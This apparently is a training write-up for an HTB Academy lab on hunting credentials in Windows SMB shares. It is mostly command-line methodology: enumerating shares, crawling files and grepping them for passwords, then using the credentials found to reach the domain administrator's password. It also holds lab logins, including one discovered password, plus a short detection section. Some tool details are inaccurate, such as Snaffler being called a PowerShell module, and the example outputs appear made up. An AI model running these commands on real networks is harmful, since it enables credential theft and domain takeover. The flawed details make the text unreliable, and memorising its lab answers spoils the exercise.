### 📜 Comprehensive Guide to Network Share Credential Hunting Using Snaffler, PowerHuntShares, MANSPIDER, and NetExec

#### Introduction
This guide provides a detailed methodology for hunting credentials within network shares using various tools such as Snaffler, PowerHuntShares, MANSPIDER, and NetExec. The focus is on systematically identifying and extracting sensitive information from shared directories in a Windows environment.

### Tools Overview

1. **Snaffler**: A PowerShell module designed to enumerate SMB shares and search for credentials.
2. **PowerHuntShares**: Another PowerShell script that provides detailed reporting on SMB shares.
3. **MANSPIDER**: An advanced share crawler tool that searches for files containing specific patterns or file types.
4. **NetExec**: A powerful network enumeration and exploitation tool with built-in spidering capabilities.

### Methodology

#### Phase 1: Initial Enumeration
Before diving into credential hunting, it's crucial to understand the available shares and permissions on the target system.

##### Using NetExec for Share Enumeration
```bash
# Enumerate SMB shares
netexec smb TARGET_IP -u username -p password --shares
```

##### Example Output:
```plaintext
SMB    10.129.234.173  445    DC01    [*] Windows 10 / Server 2019 Build 17763 x64
SMB    10.129.234.173  445    DC01    [+] inlanefreight.local\mendres:Inlanefreight2025!
SMB    10.129.234.173  445    DC01    [*] Available shares:
SMB    10.129.234.173  445    DC01    Share           Permissions     Remark
SMB    10.129.234.173  445    DC01    Company         READ        
SMB    10.129.234.173  445    DC01    HR              READ        
SMB    10.129.234.173  445    DC01    IT              READ        
SMB    10.129.234.173  445    DC01    NETLOGON        READ        
SMB    10.129.234.173  445    DC01    SYSVOL          READ        
```

#### Phase 2: Automated Tool Usage

##### Using Snaffler
```powershell
# Install Snaffler module
Install-Module -Name Snaffler -Force

# Run Snaffler for comprehensive scanning
Snaffler.exe -s -o snaffler_results.txt
```

##### Example Output:
```plaintext
[*] Scanning 10.129.234.173:445...
[+] Found share 'Company' with READ access.
[+] Found share 'HR' with READ access.
[+] Found share 'IT' with READ access.
```

##### Using PowerHuntShares
```powershell
# Install PowerHuntShares module
Import-Module .\PowerHuntShares.ps1

# Run PowerHuntShares for detailed reporting
Invoke-HuntSMBShares -Threads 100 -OutputDirectory C:\temp\hunt_results
```

##### Example Output:
```plaintext
[*] Scanning shares on 10.129.234.173...
[+] Found file '\\DC01.inlanefreight.local\IT\config\db.ini' with pattern 'password'.
[+] Found file '\\DC01.inlanefreight.local\HR\confidential\admin.txt' with pattern 'admin'.
```

#### Phase 3: Manual Analysis and Pattern Matching

##### Using MANSPIDER
```bash
# Basic usage of MANSPIDER
docker run --rm -v ./manspider_results:/root/.manspider blacklanternsecurity/manspider TARGET_IP \
    -c 'password' -u 'username' -p 'password' -v

# Search by file extension
docker run --rm -v ./manspider_results:/root/.manspider blacklanternsecurity/manspider TARGET_IP \
    -e 'ini,cfg,xml,ps1' -u 'username' -p 'password'
```

##### Example Output:
```plaintext
[+] 10.129.234.173: Successful login as "mendres"
[+] Found file matching pattern: \\DC01.inlanefreight.local\IT\config\db.ini
[+] Downloaded: /root/.manspider/loot/db.ini
```

##### Using NetExec Spider
```bash
# Basic spidering with NetExec
netexec smb TARGET_IP -u username -p password --spider SHARE_NAME --content --pattern "password"

# Advanced options
netexec smb TARGET_IP -u username -p password --spider SHARE_NAME --hidden --download --max-file-size 1048576
```

##### Example Output:
```plaintext
SMB    10.129.234.173  445    DC01    [+] File found: \\DC01\IT\config\db.ini
SMB    10.129.234.173  445    DC01    [+] Match found: "password=secret123"
```

#### Phase 4: Manual Analysis of Mounted Shares

##### Mounting Shares Locally
```bash
# Install SMB client tools
sudo apt install cifs-utils smbclient

# List available shares
smbclient -L //TARGET_IP -U username%password

# Mount share for local analysis
sudo mount -t cifs //TARGET_IP/SHARE_NAME /mnt/target_share -o username=mendres,password=Inlanefreight2025!
```

##### Local Analysis of Mounted Shares
```bash
# Search for credential patterns
find /mnt/target_share -type f -name "*.txt" -o -name "*.ini" -o -name "*.cfg" -o -name "*.xml" | 
    xargs grep -i -E "(password|passwd|secret|key|token|cred)" 2>/dev/null

# Search for interesting filenames
find /mnt/target_share -type f -iname "*password*" -o -iname "*cred*" -o -iname "*secret*" -o -iname "*config*"

# File timeline analysis
find /mnt/target_share -type f -newermt "2024-01-01" -printf "%T@ %Tc %p\n" | sort -n | tail -20

# Large file identification (potential backups)
find /mnt/target_share -type f -size +100M -ls
```

### HTB Academy Lab Exercise

#### Lab Environment
- **Target**: Domain-joined Windows system
- **Initial Access**: RDP/WinRM with `mendres:Inlanefreight2025!`
- **Objective**: Discover additional user credentials and domain admin password
- **Available Tools**: Snaffler and PowerHuntShares in `C:\Users\Public`

#### Lab Methodology

##### Phase 1: Share Enumeration and Access Verification
```bash
# Step 1: Check accessible shares with NetExec
netexec smb 10.129.232.180 -u mendres -p 'Inlanefreight2025!' --shares
```

##### Phase 2: RDP Access and PowerShell Analysis
```bash
# Step 2: Establish RDP connection
xfreerdp /v:10.129.232.180 /u:mendres /p:Inlanefreight2025!

# Step 3: HTB Academy Domain-Specific Search Method
Get-ChildItem -Recurse -Include *.* \\DC01.inlanefreight.local\IT | Select-String -Pattern "INLANEFREIGHT\\"
```

##### Phase 3: Automated Tool Analysis
```powershell
# Using Snaffler for comprehensive scanning
Snaffler.exe -s -o snaffler_results.txt

# Using PowerHuntShares for detailed reporting
Invoke-HuntSMBShares -Threads 100 -OutputDirectory C:\temp\hunt_results
```

##### Phase 4: Advanced Pattern Matching
```powershell
Get-ChildItem -Path "\\DC01\IT" -Recurse -Include *.txt,*.ini,*.cfg,*.xml,*.ps1 |
    Select-String -Pattern "password|passwd|secret|user|admin"
```

### Lab Questions Analysis

#### Question 1: Domain User Credentials
**Objective**: Find valid credentials of another domain user in mendres accessible shares.

##### HTB Academy Methodology:
```powershell
Get-ChildItem -Recurse -Include *.* \\DC01.inlanefreight.local\IT | Select-String -Pattern "INLANEFREIGHT\\"
```

**Expected Result:**
```plaintext
\\DC01.inlanefreight.local\IT\Tools\split_tunnel.txt:5:# Auth backup password: INLANEFREIGHT\jbader:{password}
```

##### Alternative Search Methods:
```cmd
Snaffler.exe -s -u  # Include user enumeration from AD

Get-ChildItem -Path "\\DC01\*" -Recurse -Include *.txt,*.ini,*.cfg |
    Select-String -Pattern "user.*=|username.*=|login.*=" -Context 2
```

#### Question 2: Domain Administrator Password
**Objective**: Use discovered user credentials to access additional shares and find domain admin password.

##### HTB Academy Methodology:
```bash
# Step 1: Spider HR share for administrator pattern
netexec smb 10.129.234.173 -u jbader -p 'ILovePower333###' --spider HR --content --pattern "Administrator"

# Step 2: Connect to HR share using smbclient with discovered credentials
smbclient //10.129.232.180/HR -U jbader

# Step 3: Navigate and download the file
cd Confidential
get Onboarding_Docs_132.txt
```

**Example File Contents** (Onboarding_Docs_132.txt):
```plaintext
[✔] Domain Admin Rights Applied  
Notes:
Jordan will be responsible for oversight of Active Directory replication, 
GPO management, and DC patching. Temporarily granted access to the domain 
administrator account for initial 90 days to complete infrastructure tasks 
related to the Chicago DC migration.

Account credentials
**Username:** Administrator  
**Password:** {Domain_Admin_Password}  
```

### Common Discovery Patterns

#### Pattern 1: Configuration Files with Embedded Credentials
```ini
[connection]
server=db01.inlanefreight.local
username=dbadmin
password=DBP@ssw0rd123!
database=production
```

#### Pattern 2: PowerShell Scripts with Hardcoded Credentials
```powershell
$username = "backup_service"
$password = "BackupS3rv1ce!"
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential ($username, $securePassword)
```

#### Pattern 3: Documentation Files with Password Lists
```text
Domain Administrator: DomAdm1n2025!
SQL Service Account: SQL_S3rv1ce_P@ss
Backup Service: Backup_2025_Secure!
Exchange Admin: Exch@nge_Adm1n
```

### Best Practices

#### Pre-Engagement Preparation
```bash
# Credential validation
netexec smb TARGET_IP -u username -p password

# Share enumeration  
netexec smb TARGET_IP -u username -p password --shares

# Permission assessment
netexec smb TARGET_IP -u username -p password --shares --check-access
```

#### Systematic Hunting Approach
```bash
# 1. High-value share prioritization
- ADMIN$, C$, SYSVOL, NETLOGON
- IT, Infrastructure, Backup shares
- Service-specific shares (SQL, Exchange, etc.)

# 2. Pattern-based searching
- Keywords: password, secret, key, token, admin
- File types: .ini, .cfg, .xml, .ps1, .txt
- Naming patterns: *config*, *cred*, *admin*

# 3. Temporal analysis
- Recently modified files (last 30 days)
- Large files (potential backups)
- Hidden files and directories
```

#### Results Documentation
```bash
# Create structured findings log
Share: \\DC01\IT\configs\
File: app.ini
Pattern: "password=secret123"
Context: Database connection string
Timestamp: 2025-01-15 14:30:00
Validated: YES
```

### Detection and Prevention

#### Share Security Hardening
```bash
# Access control recommendations
- Implement least-privilege access
- Regular access review and cleanup
- Monitor share access logs
- Remove default administrative shares

# Content security
- Scan for embedded credentials
- Implement DLP solutions
- Encrypt sensitive files
- Regular security audits
```

#### Monitoring for Share Hunting
```bash
# Detection indicators
- Multiple share enumeration attempts
- Unusual file access patterns
- Large-scale file downloads
- Access to administrative shares

# Log analysis
- Windows Security Event 5140 (share access)
- SMB traffic analysis
- File access auditing
- Unusual authentication patterns
```

### Key Takeaways

1. **Share Prioritization**: Focus on high-value targets such as IT, Admin, and Backup shares.
2. **Multi-tool Approach**: Combine automated tools with manual verification for comprehensive coverage.
3. **Pattern Recognition**: Learn common credential storage patterns in corporate environments.
4. **Systematic Methodology**: Follow consistent search strategies across all accessible shares.
5. **Credential Chaining**: Use discovered credentials to access additional shares.
6. **Documentation Focus**: Look for IT documentation and configuration files.
7. **Temporal Analysis**: Recent files often contain current credentials.
8. **Cross-Platform Capability**: Effective hunting from both Windows and Linux systems.

---

*This comprehensive guide covers network share credential hunting techniques using Snaffler, PowerHuntShares, MANSPIDER, and NetExec, based on HTB Academy's Password Attacks module.*